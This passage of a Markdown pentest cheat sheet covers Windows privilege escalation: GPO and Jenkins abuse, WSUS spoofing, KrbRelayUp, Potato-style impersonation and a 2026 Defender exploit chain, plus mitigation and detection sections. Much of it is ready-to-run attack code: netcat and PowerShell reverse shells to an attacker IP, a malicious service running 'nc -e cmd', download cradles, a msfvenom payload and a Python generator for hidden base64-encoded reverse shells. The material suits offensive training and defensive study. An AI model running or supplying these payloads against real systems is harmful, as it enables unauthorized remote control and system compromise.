📌 **GPOddity:** if you have write on the GPO object in LDAP only (not on its files in SYSVOL), or you managed to **NTLM relay** an account that has it, you change the `gPCFileSysPath` attribute to point to your SMB share containing a malicious GPO, and the machines pull the policy from you. Details are in the Synacktiv article in the references.

> 🧪 **Worked example:** BloodHound: the `IT-Support` group (which we are in) has **GenericWrite** on the `Workstations-Policy` GPO linked to the workstations OU → `SharpGPOAbuse.exe --AddLocalAdmin --UserAccount student1 --GPOName "Workstations-Policy"` → `gpupdate /force` (or wait) → `student1` is local admin on every workstation → remove the change afterwards. (More details in the AD-Privilege-Escalation note, GPO section.)

---

# 🏭 Feature Abuse – Jenkins (Enterprise Applications)

📌 **The idea:** Many enterprise programs (CI/CD, monitoring, management) need **Administrator / SYSTEM** rights on Windows and were not designed with security in mind. **Feature abuse** = using a **legitimate** feature of the program to run commands. There is no vulnerability and no patch, so the blue team rarely focuses on it.

**Two ways to run commands on the Jenkins Master:**

| Permission | The method |
|---|---|
| **Admin** on Jenkins | `http://<jenkins>/script` → the **Script Console** runs Groovy |
| **Configure** on a build (not admin) | Add a **Build Step** → "Execute Windows Batch Command" → `powershell -c <command>` |

```groovy
// Script Console (Admin)
def sout = new StringBuffer(), serr = new StringBuffer()
def proc = '[INSERT COMMAND]'.execute()
proc.consumeProcessOutput(sout, serr)
proc.waitForOrKill(1000)
println "out> $sout err> $serr"
```

---

# 🔄 WSUS over HTTP

[![GitHub](https://img.shields.io/badge/GitHub-GoSecure%2Fpywsus-181717?logo=github)](https://github.com/GoSecure/pywsus)

![WSUS over HTTP](../images/diag-lpe-wsus.png)
*(1) `WUServer` over **http** → (2) the update check passes through you (proxy, ARP or WPAD) → (3) a fake "update" = a Microsoft-signed binary (PsExec) with your arguments → (4) the machine installs it as SYSTEM.*

```powershell
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer
```

📌 **Explanation:** Companies use **WSUS** (an internal server) to distribute updates. If `UseWUServer = 1` and `WUServer` starts with **`http://`** (not https), the connection is not encrypted. If you can **MITM** that traffic (or control the user's proxy, because Windows Update uses the user's proxy in some configurations), you can inject a fake "update": a Microsoft-signed binary (such as `PsExec`) with arguments of your choice, which the Windows Update service runs as **SYSTEM**. **pywsus** runs a fake WSUS server for this purpose.

> 🧪 **Worked example:** `reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer` → `http://wsus.corp.local:8530` → from a machine on the same segment: ARP spoofing + `pywsus.py -H <attacker IP> -p 8530 -e PsExec64.exe -c '-accepteula -s cmd.exe /c "net localgroup administrators corp\student1 /add"'` → the machine checked for updates → it ran the "update" as SYSTEM.

---

# 🎟️ KrbRelayUp (Domain-joined)

[![GitHub](https://img.shields.io/badge/GitHub-Dec0ne%2FKrbRelayUp-181717?logo=github)](https://github.com/Dec0ne/KrbRelayUp)

![KrbRelayUp](../images/diag-lpe-krbrelayup.png)
*(1) a new machine account (MAQ) → (2) a COM trigger makes `HOST$` do Kerberos auth to a local listener → (3) relay to LDAP → RBCD on `HOST$` → (4) S4U as Administrator → (5) SCM → a service as SYSTEM. Requires that **LDAP signing is not enforced**.*

```powershell
# 1) Relay: creates a new machine account and configures RBCD on the current machine
.\KrbRelayUp.exe relay -Domain <domain.local> -CreateNewComputerAccount -ComputerName evil$ -ComputerPassword <Pass123!>

# 2) Spawn: gets a ticket as Administrator on the machine and starts SYSTEM
.\KrbRelayUp.exe spawn -m rbcd -d <domain.local> -dc <DC.domain.local> -cn evil$ -cp <Pass123!>
```

📌 **Explanation:** A **general** privesc on any domain-joined machine if **LDAP Signing is not enforced** (the old default) and any user can add machine accounts (`ms-DS-MachineAccountQuota = 10` by default). The idea:
1. It forces the machine account (SYSTEM) to perform local **Kerberos authentication** and **relays it to LDAP** on the DC.
2. With that authentication it modifies `msDS-AllowedToActOnBehalfOfOtherIdentity` on the machine itself (**RBCD**) so it trusts a machine account you created.
3. With that machine account it requests an **S4U** ticket as Administrator on the machine and starts a service as SYSTEM.

⚠️ The syntax differs a little between versions, so check the README. There are also `shadowcred` and `adcs` modes instead of `rbcd`.

> 🧪 **Worked example:** an ordinary domain user on `WS01`, a DC that does not enforce LDAP signing, and MachineAccountQuota = 10 → `KrbRelayUp.exe relay ... -CreateNewComputerAccount -ComputerName evil$` → `KrbRelayUp.exe spawn -m rbcd ... -cn evil$` (the commands above) → cmd as **SYSTEM** on `WS01` → afterwards remove the RBCD from `WS01$` and report `evil$`. The same RBCD idea as in the **AD-Kerberos-Delegation** note.

---

# 🧵 Named Pipe Client Impersonation

![Named pipe impersonation](../images/diag-lpe-named-pipe.png)
*(1) a process with **SeImpersonate** creates a named pipe → (2) it tricks / forces a component running as SYSTEM to connect to it (RPC, DCOM, Spooler, EFS) → (3-4) `ImpersonateNamedPipeClient` → the SYSTEM token → (5) a new process as SYSTEM. This is the idea behind **all the Potatoes**.*

```powershell
[System.IO.Directory]::GetFiles("\\.\pipe\")                 # all existing named pipes
Get-ChildItem \\.\pipe\
.\accesschk.exe /accepteula -w \pipe\* | findstr /i "Everyone Users"
```

📌 **Explanation:** **Named Pipe** = a communication channel between processes. The server that created the pipe can call `ImpersonateNamedPipeClient()` and take **the identity of the client** that connected to it, **provided it has SeImpersonatePrivilege**. This is exactly the basis of PrintSpoofer and most Potatoes: you create a pipe and force a service running as SYSTEM to connect to it.
🎯 Also look for third-party programs' pipes that are open to `Everyone` with write. You may be able to send them commands that run as SYSTEM.

> 🧪 **Worked example:** `xp_cmdshell` on a SQL Server running as `NT Service\MSSQLSERVER` → `whoami /priv` → SeImpersonate → `PrintSpoofer64.exe -c "cmd /c whoami > C:\Temp\o.txt"` → `nt authority\system`. PrintSpoofer creates a pipe of the form `\\.\pipe\<random>\pipe\spoolss` and makes the Spooler (SYSTEM) connect to it → exactly what the drawing shows.

---

# 🧾 CVE-2019-1388 (Certificate Dialog)

📌 **The idea:** From Windows 7 to Windows 10 1809 / Server 2019 without the November 2019 patch, the UAC window shows the program's certificate details, and an "Issued by" link there opens **a browser running as SYSTEM**.

![CVE-2019-1388](../images/diag-lpe-cve-2019-1388.png)
*(1-2) a UAC prompt for `hhupd.exe` → certificate details → the "Issued by" link → (3) the browser opens as a child of `consent.exe` = **SYSTEM** → (4) Save As → `cmd.exe` → (5) cmd as SYSTEM. Needs a GUI and an unpatched machine.*

📌 **Steps (needs a GUI):**
1. Right-click `hhupd.exe` (an old program signed with a certificate that has this link) → **Run as administrator**.
2. In the UAC window: **Show more details** → **Show information about the publisher's certificate**.
3. Click the link in **Issued by** → the browser opens as SYSTEM. Close the UAC window.
4. In the browser: **Save As** (`Ctrl + S`) → type `C:\Windows\System32\cmd.exe` in the address bar and press Enter → cmd as SYSTEM.

---

# 🗑️ Arbitrary File Delete / Move → SYSTEM

📌 **The idea:** Many vulnerabilities in programs (antivirus, updaters, installers) only let you make a privileged process **delete** or **move** a file/folder of your choice (usually through **symlinks / junctions**). That alone is not a shell, but it can be turned into SYSTEM:
- **Config.msi rollback:** when Windows Installer installs an MSI, it creates a `C:\Config.msi` folder with rollback scripts. If you can **delete** that folder at the right moment and recreate it with your own rollback script, the installer runs it as SYSTEM during the rollback.
- **Junctions:** you create a junction from a folder you control to a protected folder (`C:\Windows\System32\...`), so when the privileged process writes / deletes in your folder, it actually affects the protected one.

📌 This is an advanced technique used to exploit specific CVEs, not a misconfiguration you find through enumeration.

![Arbitrary file delete → SYSTEM](../images/diag-lpe-file-delete.png)
*(1) an MSI install creates `C:\Config.msi` → (2) the vulnerability makes a privileged process **delete it** → (3) you create it with a weak ACL and add rollback files → (4-5) the Installer rolls back using your files as SYSTEM → code execution.*

---

# 🛡️💥 ShieldBreak – exploiting Microsoft Defender itself (2026)

> ℹ️ **CVE-2026-69414** (CVSS 7.8): its PoC was published on 12 August 2026 by the researcher **Nightmare Eclipse / Chaotic Eclipse**. It works on **Windows 11 25H2** and **Windows Server 2025** (the researcher says Windows 10 is affected too but untested). It goes from **an ordinary user to SYSTEM**, and requires Defender to be **running**.
> ⚠️ The PoC is not included here. This note explains the idea, the techniques it uses, and how to detect it. Patch status: Microsoft said it is "working on an update", and Tom's Hardware's test on a fully updated Windows 11 machine did not succeed, so it has probably been closed. Check the **CVE-2026-69414** page on MSRC.

## The basic idea

**Defender runs as SYSTEM** and performs file operations (scan, quarantine, remediation, cloud hydration). If an ordinary user can control **the file Defender writes or the place it writes to**, they can make Defender write a malicious file to a protected location such as `System32`. So the antivirus itself becomes a tool for writing with SYSTEM privileges.

## The exploitation chain

```mermaid
flowchart TD
    A["1. EICAR file<br/>forces Defender to scan and remediate"] --> B["2. Object Manager Symlinks<br/>redirect the scan path to System32"]
    B --> C["3. Cloud Filter API (cfapi) callback<br/>changes the file content during the cloud-hydration scan"]
    C --> D["4. CLFS<br/>swaps the identity file and the hydration data"]
    D --> E["5. Defender, as SYSTEM, writes<br/>C:\Windows\System32\phoneinfo.dll"]
    E --> F["6. Scheduled Task QueueReporting<br/>runs wermgr.exe -upload with highest privileges"]
    F --> G["7. wer.dll loads phoneinfo.dll<br/>(Phantom DLL)"]
    G --> H["conhost.exe as NT AUTHORITY\SYSTEM"]
```

## The techniques it combines (each one is worth understanding on its own)

### 1) Bait File (EICAR)

📌 **EICAR** is an agreed test string that every antivirus treats as "malware". It is used here as bait: you put it in a file to force Defender **to deal with that file** (scan and remediation) at the moment you choose. The same bait was used in RoguePlanet.

### 2) Object Manager Symbolic Links

📌 Windows has an **Object Manager** (an internal namespace such as `\??\`, `\Device\` and `\RPC Control\`). Any user can create **symbolic links** in certain parts of this namespace. Combined with a **junction** on a folder, they make a normal-looking path (`C:\Users\me\folder\file`) actually resolve to another path (`C:\Windows\System32\...`). So the privileged process (Defender) **believes it is handling your file** while it is actually handling a file in System32. (This is the same basis as the Arbitrary File Delete / Move section above.)
🔧 James Forshaw's tools (`CreateSymlink` and `CreateMountPoint` in **symboliclink-testing-tools**) are the reference for understanding this idea.

### 3) Cloud Filter API (cfapi) – Cloud Hydration

📌 The **Cloud Filter API** is what makes OneDrive "Files On-Demand" work: the file appears on disk as an (empty) **placeholder**, and when someone opens it the **sync provider** receives a **callback** and fetches the content ("hydration"). Any user can register as a **sync root provider** on a folder they own.
🎯 ShieldBreak registers its own callback, so when Defender scans the file and requests its content, **the user decides what that content is and when it changes**: they give Defender one content first and swap it afterwards.

### 4) CLFS (Common Log File System)

📌 **CLFS** is a logging system inside the Windows kernel (`.blf` files), historically known for many privesc vulnerabilities. Here it is used as part of the **file swapping** during the scan, so that the file Defender finally writes is the malicious DLL.

### 5) Phantom DLL Hijacking through a Scheduled Task

📌 `wer.dll` (the Windows Error Reporting library) contains code that **tries to load `phoneinfo.dll`** from System32, a file that **does not exist by default** in Windows (**Phantom DLL**). The **QueueReporting** scheduled task runs `wermgr.exe -upload` with "Run with highest privileges". So once `phoneinfo.dll` exists, any run of this task loads it **as SYSTEM**.
🎯 This is an excellent example for the **DLL Hijacking (Phantom DLL)** section: loading is not the hard part, **writing to System32** is, and that is exactly what ShieldBreak solves by exploiting Defender. (The same phantom DLL can be used after any primitive that gives you a write in System32, such as SeManageVolume or SeRestore.)

## The family: other Defender and Windows vulnerabilities from the same researcher (2026)

| Name | CVE | The idea |
|---|---|---|
| **BlueHammer / RedSun / UnDefend** | — | A series of Defender vulnerabilities in April 2026; BlueHammer was seen exploited in the wild weeks after publication |
| **RoguePlanet** | CVE-2026-50656 | A **race condition (TOCTOU)** in the quarantine process of `mpengine.dll`: it uses virtual disks and native NT file operations to make Defender overwrite system files. Patched in July 2026 (engine `1.1.26060.3008`) |
| **ShieldBreak** | CVE-2026-69414 | Explained above: a completely different route (cfapi + CLFS) to the same result, so the RoguePlanet patch did not protect against it |
| **LegacyHive** | CVE-2026-62832 | **Link following** in the User Profile Service: a user with the credentials of another local account can make the service load a different user's registry hive → access to their data and admin rights. Patched in August 2026 |

📌 **The lesson:** any component running as SYSTEM that performs operations on files a user can control (antivirus, backup agents, updaters) is an **attack surface**. A patch closes only this one method, not the whole idea.

## Enumeration and detection (for defense and the lab)

```powershell
# the Defender version (engine / platform)
Get-MpComputerStatus | select AMEngineVersion,AMProductVersion,AntivirusEnabled,RealTimeProtectionEnabled,IsTamperProtected

# phoneinfo.dll should not exist by default
Test-Path C:\Windows\System32\phoneinfo.dll
Get-Item C:\Windows\System32\phoneinfo.dll -ErrorAction SilentlyContinue | select FullName,CreationTime,LastWriteTime

# the scheduled task that loads it
Get-ScheduledTask -TaskName QueueReporting | select TaskPath,State
(Get-ScheduledTask -TaskName QueueReporting).Actions
Get-ScheduledTask -TaskName QueueReporting | Get-ScheduledTaskInfo      # last run

# registered sync roots (Cloud Filter) – one that is unknown and not OneDrive = suspicious
Get-ChildItem "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\SyncRootManager" -ErrorAction SilentlyContinue | select PSChildName
```

📌 **Explanation:**
- **The engine version:** compare it with the version containing the fix on the MSRC page.
- **`phoneinfo.dll` present in System32** = a very strong sign of exploitation (or of any phantom DLL hijack done the same way).
- **QueueReporting** ran at an odd time, or `wermgr.exe` created a child process (`conhost.exe` / `cmd.exe`) as SYSTEM = suspicious.
- A **sync root provider** registered under an unknown name (not OneDrive / Dropbox / Google Drive) = suspicious.

## Protection (until the patch is applied)

- Apply the latest **Defender platform / engine updates** (Defender usually updates itself; make sure the machine receives them).
- Keep **Tamper Protection** on.
- **ASR rules** in **Block** mode, not Audit.
- **Application Control** (WDAC / AppLocker) to prevent unsigned DLLs from loading in System32.
- EDR rules for: `wermgr.exe` or `conhost.exe` creating unexpected processes, new DLLs loaded from System32 outside update windows, changes to `phoneinfo.dll`, and unusual runs of QueueReporting.
- Reduce the number of accounts with local admin, and hunt through telemetry starting from 12 August 2026.

---

# 👑 From Admin / High to SYSTEM

[![Docs](https://img.shields.io/badge/Microsoft-Sysinternals%20PsExec-0078D4?logo=microsoft)](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec)
[![GitHub](https://img.shields.io/badge/GitHub-decoder--it%2Fpsgetsystem-181717?logo=github)](https://github.com/decoder-it/psgetsystem)

![From Admin to SYSTEM](../images/diag-lpe-admin-system.png)
*From local admin (high integrity) to SYSTEM: **PsExec -s** (service → 7045), a **scheduled task / service** as SYSTEM (4698 / 7045), **token theft** with SeDebug, or **PPID spoofing**. They all work; the difference is the trace they leave.*

```powershell
# 1) PsExec
.\PsExec64.exe -accepteula -s -i cmd.exe

# 2) a new service
sc.exe create evilsvc binPath= "cmd /c C:\Users\Public\nc64.exe <IP> <PORT> -e cmd.exe" start= demand
sc.exe start evilsvc
sc.exe delete evilsvc

# 3) a Scheduled Task as SYSTEM
schtasks /create /tn evil /tr "C:\Users\Public\evil.exe" /sc once /st 00:00 /ru SYSTEM
schtasks /run /tn evil
schtasks /delete /tn evil /f

# 4) SeDebug → inherit the token of a process running as SYSTEM
. .\psgetsys.ps1
ImpersonateFromParentPid -ppid (Get-Process winlogon)[0].Id -command "C:\Windows\System32\cmd.exe" -cmdargs ""
```

📌 **Explanation:** Once you are a **High Integrity admin** (after UAC), reaching SYSTEM is easy because an admin can create services and tasks:
- **PsExec `-s`:** creates a temporary service and runs the command as SYSTEM (`-i` is interactive on the desktop).
- **A new Service / Task:** the same idea by hand. Services, and tasks with `/ru SYSTEM`, run as SYSTEM.
- **psgetsystem:** uses SeDebugPrivilege (which an admin has) to create a new process **whose parent is a process running as SYSTEM** (such as `winlogon`), so it inherits its token.

## From LOCAL SERVICE / NETWORK SERVICE to Full Privileges

[![GitHub](https://img.shields.io/badge/GitHub-itm4n%2FFullPowers-181717?logo=github)](https://github.com/itm4n/FullPowers)

```powershell
whoami /priv              # few privileges (without SeImpersonate, for example)
.\FullPowers.exe -c "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd" -z
```

📌 **Explanation:** If you became `LOCAL SERVICE` or `NETWORK SERVICE` but the service was created with limited privileges (without SeImpersonate), **FullPowers** creates a scheduled task with the same account and asks for the **default privileges** of that account by name (including **SeImpersonate** and **SeAssignPrimaryToken**). Then you use a Potato → SYSTEM. The full steps are in the Restricted Token scenario in section 6.

> 🧪 **Worked example:** after a UAC bypass we have a **High** cmd as local admin, but `lsadump::secrets` needs SYSTEM → `PsExec64.exe -accepteula -s -i cmd.exe` → `whoami` = `nt authority\system` → `lsadump::secrets` and `lsadump::sam`. A quieter alternative: a single temporary scheduled task as SYSTEM, deleted afterwards.

---

# 1️⃣7️⃣ File Transfer

```powershell
certutil -urlcache -split -f http://<IP>/file.exe C:\Users\Public\file.exe
iwr -Uri http://<IP>/file.exe -OutFile C:\Users\Public\file.exe
(New-Object Net.WebClient).DownloadFile('http://<IP>/file.exe','C:\Users\Public\file.exe')
copy \\<IP>\share\file.exe C:\Users\Public\
```

```bash
# on your machine
python3 -m http.server 80
impacket-smbserver share . -smb2support
```

📌 **Explanation:**
- `certutil`: a certificate tool that can also download files. It exists on every Windows, but **Defender detects it** as a LOLBin.
- `iwr` / `WebClient`: the normal way in PowerShell.
- **SMB**: you create a share on your machine with impacket and copy from it directly (or run without copying: `\\<IP>\share\file.exe`).
- `C:\Users\Public` is a folder any user can write to.

---

# 1️⃣8️⃣ Reverse Shells

## Netcat

[![GitHub](https://img.shields.io/badge/GitHub-int0x33%2Fnc.exe-181717?logo=github)](https://github.com/int0x33/nc.exe)

```bash
nc -lvnp <PORT>                                    # on your machine
```

```powershell
iwr -Uri http://<IP>/nc64.exe -OutFile C:\Users\Public\nc64.exe
C:\Users\Public\nc64.exe <IP> <PORT> -e cmd        # on the victim
```

📌 **Explanation:** `-e cmd` connects the input / output of `cmd.exe` to the connection, so you control the machine from the listener.

## Invoke-PowerShellTcp (Nishang)

[![GitHub](https://img.shields.io/badge/GitHub-samratashok%2Fnishang-181717?logo=github)](https://github.com/samratashok/nishang)

```powershell
. .\Invoke-PowerShellTcp.ps1
Invoke-PowerShellTcp -Reverse -IPAddress <IP> -Port <PORT>
```

📌 **Explanation:** A reverse shell in pure PowerShell without exe files.

## msfvenom

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f exe -o shell.exe
```

📌 **Explanation:** It creates an exe containing a reverse shell. `windows/x64/shell_reverse_tcp` = **stageless** (works with `nc`). If you use `shell/reverse_tcp` (staged), you need `multi/handler` in Metasploit.

## PowerShell Base64 One-liner (Python generator)

```python
#!/usr/bin/env python3
import sys
import base64

IP = "192.168.122.1"
PORT = 7777

def gen_payload(ip, port):
    payload = f"$client = New-Object System.Net.Sockets.TCPClient(\"{ip}\", {port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + \"PS \" + (pwd).Path + \"> \";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"
    return "powershell -nop -w hidden -e " + base64.b64encode(payload.encode('utf-16-le')).decode()

def main():
    ip, port = (sys.argv[1], sys.argv[2]) if len(sys.argv) >= 3 else (IP, PORT)
    print(f"[INFO]: Generating payload for {ip=} {port=}\n")
    print(gen_payload(ip, port))

if __name__ == "__main__":
    main()
```

```bash
python3 base64_powershell.py <IP> <PORT>
```

📌 **Explanation:** The script generates a PowerShell reverse shell (a TCPClient reads commands from the connection, runs them with `iex` and returns the result) and encodes it as **Base64 of UTF-16LE**, because `powershell -e` (EncodedCommand) requires exactly that encoding. `-nop` no profile, `-w hidden` no window. (`encode('utf16')[2:]` was simplified to `encode('utf-16-le')`: the same result without removing the BOM by hand.)

---

# 1️⃣9️⃣ Cross Compilation

```bash
sudo apt install mingw-w64              # Debian / Kali / Ubuntu
sudo pacman -S mingw-w64-gcc            # Arch

x86_64-w64-mingw32-gcc hello.c -static -o hello.exe                                   # exe 64-bit
i686-w64-mingw32-gcc hello.c -static -o hello32.exe                                   # exe 32-bit
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c                                     # DLL
x86_64-w64-mingw32-gcc -mwindows -municode -O2 -s -o simpleService.exe simpleService.c   # Windows service
```

📌 **Explanation:** You compile a Windows exe / DLL from a Linux machine. `-static` bundles the libraries into the file so it needs no DLLs on the victim. `-mwindows` no console window, `-municode` uses `wmain` (Unicode), `-s` strips the symbols.

---

# 2️⃣0️⃣ Enumeration Scripts

## winPEAS

[![GitHub](https://img.shields.io/badge/GitHub-peass--ng%2FPEASS--ng-181717?logo=github)](https://github.com/peass-ng/PEASS-ng/tree/master/winPEAS)

```powershell
.\winPEASx64.exe                      # all checks
.\winPEASx64.exe quiet servicesinfo   # services only
.\winPEASx64.exe log                  # saves to out.txt
. .\winPEAS.ps1                       # the PowerShell version (winPEAS/winPEASps1/winPEAS.ps1)
```

📌 **Explanation:** The most complete tool: it checks every technique in this note and colors the results (🔴 red/yellow = very likely). The `.ps1` version is useful if the exe is caught.

## PrivescCheck

[![GitHub](https://img.shields.io/badge/GitHub-itm4n%2FPrivescCheck-181717?logo=github)](https://github.com/itm4n/PrivescCheck)

```powershell
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Report PrivescCheck_$($env:COMPUTERNAME) -Format TXT,HTML"
```

📌 **Explanation:** A clean, accurate PowerShell script (fewer false positives than winPEAS). `-Extended` extra checks, `-Report` saves a report. `-ep bypass` bypasses the Execution Policy (not a security control, just a setting).

## PowerUp

[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc)

```powershell
. .\PowerUp.ps1
Invoke-AllChecks                     # or Invoke-PrivescAudit -HTMLReport
Get-ModifiableService                # services you can modify
Get-UnquotedService                  # unquoted paths
Get-ModifiableServiceFile            # writable binaries
Invoke-ServiceAbuse -Name <SERVICE> -UserName <USER>   # exploitation: adds the user to Administrators
```

📌 **Explanation:** Checks + **exploitation** in one tool. Old and known to Defender.

## SharpUp / Seatbelt

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSharpUp-181717?logo=github)](https://github.com/GhostPack/SharpUp)
[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSeatbelt-181717?logo=github)](https://github.com/GhostPack/Seatbelt)

```powershell
.\SharpUp.exe audit
.\Seatbelt.exe -group=all
.\Seatbelt.exe -group=user
```

📌 **Explanation:** **SharpUp** = PowerUp written in C#. **Seatbelt** is a situational awareness tool: it collects a lot of information about the machine (credentials, security settings, history, tokens) without exploiting anything.

## BeRoot

[![GitHub](https://img.shields.io/badge/GitHub-AlessandroZ%2FBeRoot-181717?logo=github)](https://github.com/AlessandroZ/BeRoot)

```powershell
.\beRoot.exe
```

📌 **Explanation:** It checks the common misconfigurations (services, AlwaysInstallElevated, tasks, writable PATH folders).

## Privesc (enjoiz)

[![GitHub](https://img.shields.io/badge/GitHub-enjoiz%2FPrivesc-181717?logo=github)](https://github.com/enjoiz/Privesc)

```powershell
. .\privesc.ps1
```

📌 **Explanation:** A simple PowerShell script that looks for misconfigurations leading to privesc.

## PrivKit (Cobalt Strike BOF)

[![GitHub](https://img.shields.io/badge/GitHub-merterpreter%2FPrivKit-181717?logo=github)](https://github.com/merterpreter/PrivKit)

```text
beacon> privcheck
```

📌 **Explanation:** A **Beacon Object File** that runs inside the beacon itself (no new process and no PowerShell) and checks: unquoted paths, AlwaysInstallElevated, autologon, credential manager, privileges, and modifiable services and tasks.

---

# 🛡️ Mitigation (protection against each technique)

| Technique | Protection |
|---|---|
| **SeImpersonate / Potatoes** | Do not give service accounts privileges they do not need, use **gMSA** and virtual accounts, turn off the Print Spooler if unused |
| **SeBackup / SeRestore** | Keep the Backup Operators group empty except for dedicated accounts, monitor `reg save` on SAM / SYSTEM |
| **Weak Service Permissions** | Review every service's SDDL: no `DC` / `WD` / `WO` for Users / Authenticated Users |
| **Weak Service Binary / Folder** | Binaries in `Program Files` with the default ACL (Users = RX only) |
| **Unquoted Service Path** | Put the path in quotes in `ImagePath`, and do not allow writing to `C:\` and `Program Files` |
| **Weak Registry Permissions** | `HKLM\SYSTEM\CurrentControlSet\Services\*` for SYSTEM and Administrators only |
| **DLL Hijacking** | Do not put writable folders in the System PATH, have programs load DLLs by full path, enable `SafeDllSearchMode` |
| **AlwaysInstallElevated** | Both values = `0` (or delete them) in HKLM and HKCU |
| **Run Keys / Startup Folder** | ACLs on the keys, the folders and the exes they reference for admins only |
| **Scheduled Tasks** | Keep scripts run by SYSTEM tasks in protected folders |
| **UAC Bypass** | `ConsentPromptBehaviorAdmin = 2` (Always Notify), and admins use an ordinary account for daily work |
| **Stored Credentials (cmdkey / runas)** | Do not save admin credentials on shared machines |
| **Unattend / GPP / Configs** | Delete installation files after deployment, do not use GPP passwords, use **LAPS** |
| **PowerShell History / Hardcoded / Git** | Do not write passwords in commands or code, use a secret manager, scan repos with tools such as gitleaks |
| **Credentials in LSASS** | WDigest = 0, enable **RunAsPPL** and **Credential Guard** |
| **WSUS over HTTP** | WSUS over **HTTPS** only |
| **KrbRelayUp** | Enable **LDAP Signing** and **Channel Binding**, and `ms-DS-MachineAccountQuota = 0` |
| **Missing Patches** | Regular patch management |
| **ShieldBreak / Defender engine abuse** | The latest Defender engine updates, Tamper Protection, ASR in Block, WDAC, monitoring of `phoneinfo.dll` and QueueReporting |

---

# 2️⃣1️⃣ AMSI (for reference)

📌 **The idea:** **AMSI** (Antimalware Scan Interface) is an interface that makes PowerShell, .NET, VBScript and JScript send any code to the antivirus for scanning **before it runs**, even if the code is loaded in memory or obfuscated. That is why PowerUp and PowerView are caught even when you load them with `iex`.

📌 **How it works:** PowerShell calls `AmsiScanBuffer()` from `amsi.dll` before running any script block, and the AV answers clean or malicious.

📌 **The bypasses all rely on one idea:** making the process think AMSI is not working, or corrupting the scan result inside the process itself. But **Defender now detects most well-known public bypasses by signature**, and the scan itself may be logged.

> ℹ️ The code was removed from this note.

---

# 📚 References

- [Potatoes – Windows Privilege Escalation (Jorge Lajara)](https://jlajara.gitlab.io/Potatoes_Windows_Privesc): source of the Potatoes drawings
- [PrintSpoofer – Abusing Impersonation Privileges (itm4n)](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [Dynamic-link library search order (Microsoft Docs)](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [GPOddity – Exploiting AD GPOs through NTLM relaying (Synacktiv)](https://www.synacktiv.com/en/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [HackTricks – Windows Local Privilege Escalation](https://hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation)
- [ShieldBreak: A Full Bypass of Microsoft's Defender Patch (Cloud Security Alliance)](https://labs.cloudsecurityalliance.org/research/csa-research-note-shieldbreak-defender-patch-bypass-20260813/)
- [ShieldBreak Zero-Day PoC Claims Microsoft Defender Patch Bypass (The Hacker News)](https://thehackernews.com/2026/08/shieldbreak-zero-day-poc-claims.html)
- [Hunting Windows Defender remediation abuse and cloud files hijacking (LevelBlue SpiderLabs)](https://www.levelblue.com/blogs/spiderlabs-blog/cloud-sync-root-registrationshieldbreak-hunting-windows-defender-remediation-abuse-and-cloud-files-hijacking)
- [Windows Local Privilege Escalation Cookbook (nickvourd)](https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook): source of the enumeration and exploitation images, with a lab setup for each technique

